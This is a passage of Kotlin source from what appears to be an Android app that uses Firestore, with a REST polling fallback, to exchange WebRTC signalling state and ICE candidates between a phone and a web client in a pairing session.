                                val iceState = fields.optJSONObject("iceState")?.optString("stringValue") ?: "new"
                                val updatedMs = parseRestTimestampMs(fields.optJSONObject("updatedAt")?.optString("timestampValue"))
                                val sig = "$cmd|$cmdSeq|$answerSeq|$status|${answerSdp?.length ?: 0}"
                                if (sig != lastSignature) {
                                    lastSignature = sig
                                    onState(
                                        WebRtcSignalState(
                                            channel = channel,
                                            command = cmd,
                                            commandSeq = cmdSeq,
                                            lens = lens,
                                            withAudio = withAudio,
                                            status = status,
                                            offerSdp = offerSdp,
                                            offerSeq = offerSeq,
                                            answerSdp = answerSdp,
                                            answerSeq = answerSeq,
                                            iceState = iceState,
                                            updatedAtMs = updatedMs
                                        )
                                    )
                                }
                            }
                        }
                    }
                } catch (_: Throwable) {}
                delay(850L)
            }
        }
        return ListenerRegistration {
            active.set(false)
            job.cancel()
        }
    }

    fun listenToWebRtcRemoteIceCandidates(
        context: Context,
        sessionId: String,
        channel: String,
        onCandidate: (WebRtcIceCandidateItem) -> Unit
    ): ListenerRegistration? {
        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID

        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                val sdkListener = try {
                    fs.collection("pairing_sessions")
                        .document(sessionId)
                        .collection("webrtc")
                        .document(channel)
                        .collection("ice_candidates")
                        .whereEqualTo("sender", "WEB")
                        .addSnapshotListener { snapshots, error ->
                            if (error != null || snapshots == null) return@addSnapshotListener
                            for (change in snapshots.documentChanges) {
                                if (change.type == com.google.firebase.firestore.DocumentChange.Type.REMOVED) continue
                                val doc = change.document
                                val candStr = doc.getString("candidate") ?: continue
                                onCandidate(
                                    WebRtcIceCandidateItem(
                                        id = doc.id,
                                        sender = doc.getString("sender") ?: "WEB",
                                        channel = doc.getString("channel") ?: channel,
                                        offerSeq = doc.getLong("offerSeq") ?: 0L,
                                        candidate = candStr,
                                        sdpMid = doc.getString("sdpMid"),
                                        sdpMLineIndex = (doc.getLong("sdpMLineIndex") ?: 0L).toInt()
                                    )
                                )
                            }
                        }
                } catch (e: Exception) {
                    Log.w(TAG, "Failed WebRTC ICE SDK listener ($channel): ${e.message}")
                    null
                }
                if (sdkListener != null) return sdkListener
            }
        }

        val active = java.util.concurrent.atomic.AtomicBoolean(true)
        val seenIds = java.util.Collections.synchronizedSet(mutableSetOf<String>())
        val job = CoroutineScope(Dispatchers.IO).launch {
            while (active.get()) {
                try {
                    val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$dbId/documents/pairing_sessions/$sessionId/webrtc/$channel/ice_candidates?pageSize=60"
                    val req = Request.Builder().url(url).get().build()
                    httpClient.newCall(req).execute().use { res ->
                        if (res.isSuccessful) {
                            val docs = JSONObject(res.body?.string() ?: "{}").optJSONArray("documents")
                            if (docs != null) {
                                for (i in 0 until docs.length()) {
                                    val docObj = docs.optJSONObject(i) ?: continue
                                    val docId = docObj.optString("name").substringAfterLast('/')
                                    if (docId.isBlank() || !seenIds.add(docId)) continue
                                    val fields = docObj.optJSONObject("fields") ?: continue
                                    val sender = fields.optJSONObject("sender")?.optString("stringValue") ?: continue
                                    if (sender != "WEB") continue
                                    val cand = fields.optJSONObject("candidate")?.optString("stringValue") ?: continue
                                    onCandidate(
                                        WebRtcIceCandidateItem(
                                            id = docId,
                                            sender = sender,
                                            channel = fields.optJSONObject("channel")?.optString("stringValue") ?: channel,
                                            offerSeq = fields.optJSONObject("offerSeq")?.optString("integerValue")?.toLongOrNull() ?: 0L,
                                            candidate = cand,
                                            sdpMid = fields.optJSONObject("sdpMid")?.optString("stringValue"),
                                            sdpMLineIndex = fields.optJSONObject("sdpMLineIndex")?.optString("integerValue")?.toIntOrNull() ?: 0
                                        )
                                    )
                                }
                            }
                        }
                    }
                } catch (_: Throwable) {}
                delay(900L)
            }
        }
        return ListenerRegistration {
            active.set(false)
            job.cancel()
        }
    }

    suspend fun publishWebRtcState(
        context: Context,
        sessionId: String? = null,
        channel: String,
        status: String? = null,
        lens: String? = null,
        offerSdp: String? = null,
        offerSeq: Long? = null,
        iceState: String? = null,
        errorMessage: String? = null
    ): Boolean = withContext(Dispatchers.IO) {
        val appContext = context.applicationContext ?: context
        val targetSession = sessionId?.takeIf { it.isNotBlank() } ?: getActiveSessionId(appContext) ?: return@withContext false
        val dbId = resolveDatabaseId(appContext)
        val deviceName = "${Build.MANUFACTURER.replaceFirstChar { it.uppercase() }} ${Build.MODEL}".take(120)

        val payload = hashMapOf<String, Any>(
            "id" to channel,
            "channel" to channel,
            "deviceName" to deviceName,
            "updatedAt" to FieldValue.serverTimestamp()
        )
        status?.let { payload["status"] = it }
        lens?.let { payload["lens"] = it }
        offerSdp?.let { payload["offerSdp"] = it.take(25000) }
        offerSeq?.let { payload["offerSeq"] = it.coerceAtLeast(0L) }
        iceState?.let { payload["iceState"] = it.take(40) }
        errorMessage?.let { payload["errorMessage"] = it.take(300) }

        var ok = false
        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                try {
                    fs.collection("pairing_sessions")
                        .document(targetSession)
                        .collection("webrtc")
                        .document(channel)
                        .set(payload, SetOptions.merge())
                        .await()
                    ok = true
                } catch (e: Exception) {
                    Log.w(TAG, "Firestore WebRTC state write error ($channel): ${e.message}")
                }
            }
        }
        if (!ok) {
            val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID
            ok = writeWebRtcStateViaRest(
                projectId = projectId,
                databaseId = dbId,
                sessionId = targetSession,
                channel = channel,
                deviceName = deviceName,
                status = status,
                lens = lens,
                offerSdp = offerSdp,
                offerSeq = offerSeq,
                iceState = iceState,
                errorMessage = errorMessage
            )
        }
        ok
    }

    private fun writeWebRtcStateViaRest(
        projectId: String,
        databaseId: String,
        sessionId: String,
        channel: String,
        deviceName: String,
        status: String?,
        lens: String?,
        offerSdp: String?,
        offerSeq: Long?,
        iceState: String?,
        errorMessage: String?
    ): Boolean {
        return try {
            val fields = JSONObject().apply {
                put("id", JSONObject().put("stringValue", channel))
                put("channel", JSONObject().put("stringValue", channel))
                put("deviceName", JSONObject().put("stringValue", deviceName))
                put("updatedAt", JSONObject().put("timestampValue", java.time.Instant.now().toString()))
                if (status != null) put("status", JSONObject().put("stringValue", status))
                if (lens != null) put("lens", JSONObject().put("stringValue", lens))
                if (offerSdp != null) put("offerSdp", JSONObject().put("stringValue", offerSdp.take(25000)))
                if (offerSeq != null) put("offerSeq", JSONObject().put("integerValue", offerSeq.coerceAtLeast(0L).toString()))
                if (iceState != null) put("iceState", JSONObject().put("stringValue", iceState.take(40)))
                if (errorMessage != null) put("errorMessage", JSONObject().put("stringValue", errorMessage.take(300)))
            }
            val maskList = mutableListOf("id", "channel", "deviceName", "updatedAt")
            if (status != null) maskList.add("status")
            if (lens != null) maskList.add("lens")
            if (offerSdp != null) maskList.add("offerSdp")
            if (offerSeq != null) maskList.add("offerSeq")
            if (iceState != null) maskList.add("iceState")
            if (errorMessage != null) maskList.add("errorMessage")
            val mask = maskList.joinToString("&") { "updateMask.fieldPaths=$it" }
            val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$databaseId/documents/pairing_sessions/$sessionId/webrtc/$channel?$mask"
            val req = Request.Builder()
                .url(url)
                .patch(JSONObject().put("fields", fields).toString().toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()
            httpClient.newCall(req).execute().use { it.isSuccessful }
        } catch (t: Throwable) {
            Log.w(TAG, "REST WebRTC state write failed: ${t.message}")
            false
        }
    }

    suspend fun publishWebRtcIceCandidate(
        context: Context,
        sessionId: String,
        channel: String,
        offerSeq: Long,
        candidate: String,
        sdpMid: String?,
        sdpMLineIndex: Int
    ): Boolean = withContext(Dispatchers.IO) {
        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        val candId = "ice_mob_${System.currentTimeMillis()}_${java.util.UUID.randomUUID().toString().take(6)}"
        val payload = hashMapOf<String, Any>(
            "id" to candId,
            "sender" to "MOBILE",
            "channel" to channel,
            "offerSeq" to offerSeq.coerceAtLeast(0L),
            "candidate" to candidate.take(2000),
            "sdpMLineIndex" to sdpMLineIndex.coerceIn(0, 20),
            "createdAt" to FieldValue.serverTimestamp()
        )
        if (!sdpMid.isNullOrBlank()) {
            payload["sdpMid"] = sdpMid.take(64)
        }

        if (ensureFirebaseAvailable(appContext)) {
            val fs = getNamedFirestore(appContext, dbId)
            if (fs != null) {
                try {
                    fs.collection("pairing_sessions")
                        .document(sessionId)
                        .collection("webrtc")
                        .document(channel)
                        .collection("ice_candidates")
                        .document(candId)
                        .set(payload)
                        .await()
                    return@withContext true
                } catch (e: Exception) {
                    Log.w(TAG, "Firestore WebRTC ICE write error: ${e.message}")
                }
            }
        }
        return@withContext try {
            val projectId = resolveStringResource(appContext, "project_id") ?: DEFAULT_PROJECT_ID
            val fields = JSONObject().apply {
                put("id", JSONObject().put("stringValue", candId))
                put("sender", JSONObject().put("stringValue", "MOBILE"))
                put("channel", JSONObject().put("stringValue", channel))
                put("offerSeq", JSONObject().put("integerValue", offerSeq.coerceAtLeast(0L).toString()))
                put("candidate", JSONObject().put("stringValue", candidate.take(2000)))
                if (!sdpMid.isNullOrBlank()) {
                    put("sdpMid", JSONObject().put("stringValue", sdpMid.take(64)))
                }
                put("sdpMLineIndex", JSONObject().put("integerValue", sdpMLineIndex.coerceIn(0, 20).toString()))
                put("createdAt", JSONObject().put("timestampValue", java.time.Instant.now().toString()))
            }
            val url = "https://firestore.googleapis.com/v1/projects/$projectId/databases/$dbId/documents/pairing_sessions/$sessionId/webrtc/$channel/ice_candidates?documentId=$candId"
            val req = Request.Builder()
                .url(url)
                .post(JSONObject().put("fields", fields).toString().toRequestBody("application/json; charset=utf-8".toMediaType()))
                .build()
            httpClient.newCall(req).execute().use { it.isSuccessful }
        } catch (_: Throwable) {
            false
        }
    }

    suspend fun clearWebRtcIceCandidates(
        context: Context,
        sessionId: String,
        channel: String,
        senderFilter: String = "MOBILE"
    ) = withContext(Dispatchers.IO) {
        val appContext = context.applicationContext ?: context
        val dbId = resolveDatabaseId(appContext)
        if (!ensureFirebaseAvailable(appContext)) return@withContext
        val fs = getNamedFirestore(appContext, dbId) ?: return@withContext
        try {
            val snap = fs.collection("pairing_sessions")
                .document(sessionId)
                .collection("webrtc")
                .document(channel)
                .collection("ice_candidates")
                .whereEqualTo("sender", senderFilter)
                .get()
                .await()
            for (doc in snap.documents) {
                try { doc.reference.delete().await() } catch (_: Exception) {}
            }
        } catch (_: Exception) {}
    }
}
